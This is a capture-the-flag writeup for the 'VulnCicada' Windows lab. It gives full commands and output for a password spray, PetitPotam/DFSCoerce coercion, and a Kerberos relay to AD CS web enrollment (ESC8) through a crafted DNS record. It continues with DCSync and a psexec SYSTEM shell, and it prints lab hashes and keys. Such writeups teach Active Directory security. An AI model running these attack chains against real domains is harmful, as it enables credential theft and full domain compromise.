# VulnCicada Writeup

## Machine Information

| Machine | VulnCicada |
|---|---|
| OS | Windows Server 2022 Build 20348 |
| Difficulty | Medium |
| Target | 10.129.234.63 (`DC-JPQ225.cicada.vl`, domain `cicada.vl`) |


---

## Enumeration

### Nmap and Guest Access

nmap recon, port 2049 NFS... that's odd

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
111/tcp   open  rpcbind?
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl)
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap
2049/tcp  open  nfs
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

SMB signing was enabled and required. More importantly, the NetExec banner reported `NTLM:False`, and a guest SMB login returned `STATUS_NOT_SUPPORTED`. this detail became the central problem later @_@.

```bash
nxc smb $ip -u guest -p ''
```

```
SMB  [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB  [-] cicada.vl\guest: STATUS_NOT_SUPPORTED
```

### NFS /profiles

`showmount` exposed one export to everyone.

```bash
showmount -e $ip
```

```
Export list for 10.129.234.48:
/profiles (everyone)
```

I mounted it and listed the home directories.

```bash
sudo mount -t nfs $ip:/profiles /mnt/target_nfs -o nolock
ls -lan /mnt/target_nfs
tree /mnt/target_nfs
```

```
drwxrwxrwx+  Administrator
drwxrwxrwx+  Daniel.Marshall
...
drwxrwxrwx+  Rosie.Powell
```

```
/mnt/target_nfs
├── Administrator
│   ├── Documents  [error opening dir]
│   └── vacation.png
├── Daniel.Marshall
...
├── Rosie.Powell
│   ├── Documents  [error opening dir]
│   └── marketing.png
└── Shirley.West

14 directories, 2 files
```

![NFS Export With Per-User Directories](./images/nfs.png)

The `Documents` folders could not be opened, but the PNG files could be copied out. `vacation.png` was just a photo of a paraglider with no visible credentials.

![Administrator Profile Picture](./images/vacation.png)

`marketing.png` was different the photo showed a sticky note with a password.

![Sticky Note With the Password](./images/password.png)

The password was `Cicada123`.

I built a user list from the directory names in the `ls` output and sprayed the password.

```bash
awk -F '2024' '{print $2}' users.txt > valid_user.txt | head
nxc ldap $ip -u valid_user.txt -p 'Cicada123'
```

```
Administrator
Daniel.Marshall
...
Rosie.Powell
```

NTLM authentication failed for every account with `STATUS_NOT_SUPPORTED`, which confirmed the domain was Kerberos-only. The same spray with `-k` behaved differently.

```bash
nxc ldap $ip -u valid_user.txt -p 'Cicada123' -k
```

```
[-] cicada.vl\Administrator:Cicada123 KDC_ERR_PREAUTH_FAILED
[-] cicada.vl\Daniel.Marshall:Cicada123 KDC_ERR_PREAUTH_FAILED
...
[+] cicada.vl\Rosie.Powell:Cicada123
```

Only `Rosie.Powell` accepted the password over Kerberos.

---

## Initial Foothold

### Kerberos Ticket for Rosie

I requested a TGT for Rosie and saved it as `Rosie.Powell.ccache`.

```bash
export user="Rosie.Powell"
export pw="Cicada123"
getTGT.py $domain/Rosie.Powell:'Cicada123' -dc-ip $ip -k
```

```
[*] Saving ticket in Rosie.Powell.ccache
```

Kerberoasting and AS-REP roasting both returned nothing useful.

```bash
GetUserSPNs.py $domain/$user:"$pw" \
  -request -usersfile valid_user.txt -k -dc-ip $ip

GetNPUsers.py $domain/$user:"$pw" \
  -request -usersfile valid_user.txt -k -dc-ip $ip
```

```
[-] Principal: Administrator - KDC_ERR_S_PRINCIPAL_UNKNOWN
...
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
...
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED
```

---

## Privilege Escalation

### ESC8 on the CA

NetExec found web enrollment on HTTP and flagged ESC8.

```bash
KRB5CCNAME=Rosie.Powell.ccache nxc smb $ip -k -M enum_ca
```

```
ENUM_CA  Active Directory Certificate Services Found.
ENUM_CA  http://10.129.234.48/certsrv/certfnsh.asp
ENUM_CA  Web enrollment found on HTTP (ESC8).
```

`certipy find` showed the same thing and, because Rosie cannot enroll in any vulnerable template, no template names appeared.

```bash
KRB5CCNAME=Rosie.Powell.ccache certipy find -k -dc-ip $ip -stdout \
  -vulnerable -target DC-JPQ225.cicada.vl
```

```
Web Enrollment
  HTTP   Enabled : True
  HTTPS  Enabled : False
[!] Vulnerabilities
  ESC8 : Web Enrollment is enabled over HTTP.
Certificate Templates   : [!] Could not find any certificate templates
```

![ESC8 on the CA](./images/ESC8.png)

A browser visit to the endpoint asked for credentials, which confirmed IIS was serving the enrollment page.

![IIS Basic Auth Prompt on certsrv](./images/web.png)

### Why the NTLM Relay Failed

I tried the standard NTLM relay first.

```bash
sudo ntlmrelayx.py -t http://$ip/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController
```

```
[*] Setting up SMB Server on port 445
[*] Received connection from 10.129.234.48, attacking target http://10.129.234.48
```

The DC connected to the listener but never completed authentication, so no certificate was issued. `Coercer` could not even log in with NTLM.

```bash
coercer coerce -l 10.10.15.222 -t 10.129.234.48 -d cicada.vl \
  -u Rosie.Powell -p 'Cicada123' --always-continue
```

```
[!] Could not login as 'Rosie.Powell' with these credentials.
  | Error: SMB SessionError: 0xc00000bb - STATUS_NOT_SUPPORTED
```

NetExec's `coerce_plus` with Kerberos did trigger the callbacks.

```bash
KRB5CCNAME=Rosie.Powell.ccache nxc smb $ip -d cicada.vl -k \
  -M coerce_plus -o LISTENER=10.10.15.222 ALWAYS=true METHOD=ALL
```

```
COERCE_PLUS  VULNERABLE, DFSCoerce
COERCE_PLUS  Exploit Success, netdfs\NetrDfsAddStdRoot
COERCE_PLUS  VULNERABLE, PetitPotam
COERCE_PLUS  Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

![coerce_plus Finding Coercion Methods](./images/coerce_plus.png)

The relay still produced nothing, because the DC refused to complete NTLM auth. The web endpoint itself was fine and offered both `Negotiate` and `NTLM`.

```bash
curl -v --max-time 15 http://10.129.234.48/certsrv/certfnsh.asp
```

```
< HTTP/1.1 401 Unauthorized
< WWW-Authenticate: Negotiate
< WWW-Authenticate: NTLM
```

### Kerberos Relay Through a Crafted DNS Record

Since NTLM relay was impossible, I switched to Kerberos relay. The trick is a DNS record with a specially crafted name, the suffix forces Windows to request a Kerberos service ticket instead of falling back to NTLM. I added it with Kerberos-authenticated bloodyAD, pointing at my VPN address.

```bash
KRB5CCNAME=Rosie.Powell.ccache bloodyAD \
  --host DC-JPQ225.cicada.vl -d cicada.vl -k \
  add dnsRecord \
  DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA \
  10.10.15.222
```

```
[+] Adding "DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" to
    "DC=cicada.vl,CN=MicrosoftDNS,DC=DomainDnsZones,DC=cicada,DC=vl"
[+] has been successfully added
```

The DNS server is the DC itself, so writing the record into AD was enough no local DNS server was needed. I verified the record and then relayed with the name as the coercion listener.

```bash
KRB5CCNAME=Rosie.Powell.ccache bloodyAD \
  --host DC-JPQ225.cicada.vl -d cicada.vl -k get dnsDump
```

```
recordName: DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA.cicada.vl
A: 10.10.15.222
```

![Crafted DNS Record Added](./images/add_dns.png)

![DNS Record Verified With dnsDump](./images/check_dns_record.png)

With Kerberos in play, the relay reached the CA and authenticated successfully, but Certipy could not derive a CSR subject from the relayed identity.

```bash
sudo certipy relay -target 'http://dc-jpq225.cicada.vl/' \
  -template DomainController -forever
```

```
[*] Authenticating connection ... SUCCEED [1]
[-] Relayed NTLM authentication returned an empty username (authenticated as '\\').
    Cannot generate CSR without a valid subject.
```

![Relay Reaching the CA but Lacking a Subject](./images/failed_relay.png)

I supplied an explicit subject matching the `DomainController` template's DNS requirement.

```bash
sudo certipy relay -target 'http://dc-jpq225.cicada.vl/' \
  -template DomainController -forever \
  -subject 'CN=DC-JPQ225.cicada.vl'
```

```
[*] HTTP Request: POST .../certfnsh.asp "HTTP/1.1 200 OK"
[*] Certificate issued with request ID 88
[*] Got certificate with subject: CN=DC-JPQ225.cicada.vl
[*] Got certificate with DNS Host Name 'DC-JPQ225.cicada.vl'
[*] Certificate object SID is 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Wrote certificate and private key to 'dc-jpq225.pfx'
```

![Successful Certificate Relay](./images/success_relay.png)

## Root

### From DC Certificate to SYSTEM

`certipy auth` exchanged the certificate for a TGT and the DC machine account hash.

```bash
certipy auth -pfx dc-jpq225.pfx -dc-ip $ip
```

```
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Got TGT
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Got hash for 'dc-jpq225$@cicada.vl':
    aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

I used that ccache to DCSync the Administrator account.

```bash
KRB5CCNAME=dc-jpq225.ccache secretsdump.py -k -no-pass \
  cicada.vl/dc-jpq225\$@dc-jpq225.cicada.vl \
  -just-dc-user administrator
```

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:85a0da53871a9d56b6cd05deda3a5e87:::
Administrator:aes256-cts-hmac-sha1-96:f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a
```

Because NTLM was disabled, I used the AES256 key for Kerberos authentication with `psexec.py`.

```bash
psexec.py cicada.vl/administrator@dc-jpq225.cicada.vl \
  -k -no-pass \
  -aesKey f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a \
  -dc-ip $ip
```

```
[*] Creating service guRg on dc-jpq225.cicada.vl.....
[*] Starting service guRg.....
C:\Windows\system32> whoami
nt authority\system
```

![SYSTEM Shell via psexec](./images/system.png)

```bash
C:\Users\Administrator\Desktop> type user.txt
99dc42124269cfc37a2315efa28b006a

C:\Users\Administrator\Desktop> type root.txt
f214fbb34cb30d752012d1711c1ff546
```

---

## Lessons Learned

**A "vulnerable" finding does not mean the attack is possible.** ESC8 was reported because HTTP web enrollment was enabled, but NTLM was disabled on the DC, so the standard NTLM relay was dead on arrival. Reading the banner and the failed SMB session was more valuable than the finding itself.

**Kerberos relay needs a DNS trick.** The crafted DNS record name makes the DC request a Kerberos service ticket for the CIFS service and authenticate to the attacker with Kerberos. A normal A record pointing at the same IP does not do that.

**The DC is already the DNS server.** Adding an AD-integrated DNS record through LDAP is enough; there is no need to run a DNS service on the attacker machine.

**Relay identity and subject are separate problems.** With SPNEGO/Kerberos the relayed username can be empty, so Certipy 5.1.0 needs an explicit `-subject`. The `DomainController` template's DNS requirement makes `CN=<DC FQDN>` the right value.

**A certificate for the DC is as good as the DC.** Exchanging it through `certipy auth` gave the machine TGT and hash, which was enough to DCSync Administrator.

**When NTLM is off, use Kerberos all the way.** DCSync with the machine ccache worked, and the final `psexec.py` needed the Administrator AES256 key rather than a pass-the-hash.

---

## Tools & References

| Tool | Purpose |
|---|---|
| **nmap** | Port and service enumeration |
| **NetExec (`nxc`)** | SMB/LDAP checks, password spray, web enrollment detection, coercion via `coerce_plus` |
| **showmount / mount.nfs** | Enumerate and mount the `/profiles` NFS export |
| **bloodyAD** | DNS record add and dump, Kerberos-authenticated LDAP operations |
| **Impacket (`getTGT.py`, `GetUserSPNs.py`, `GetNPUsers.py`, `secretsdump.py`, `psexec.py`)** | Ticket requests, DCSync, remote execution |
| **certipy-ad** | AD CS enumeration, ESC8 Kerberos relay, certificate-to-TGT exchange |
| **Coercer** | Initial coercion attempt that failed because NTLM was disabled |

**References:**

- [Hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [Impacket GitHub Repository](https://github.com/fortra/impacket)
- [NetExec GitHub Repository](https://github.com/Pennyw0rth/NetExec)
- [ESC8](https://viperone.gitbook.io/pentest-everything/everything/everything-active-directory/adcs/esc8)
- [Kerberos Relay](https://www.synacktiv.com/publications/relaying-kerberos-over-smb-using-krbrelayx.html)
- [NFS Pentesting](https://hackviser.com/tactics/pentesting/services/nfs)
- [RBCD](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd)

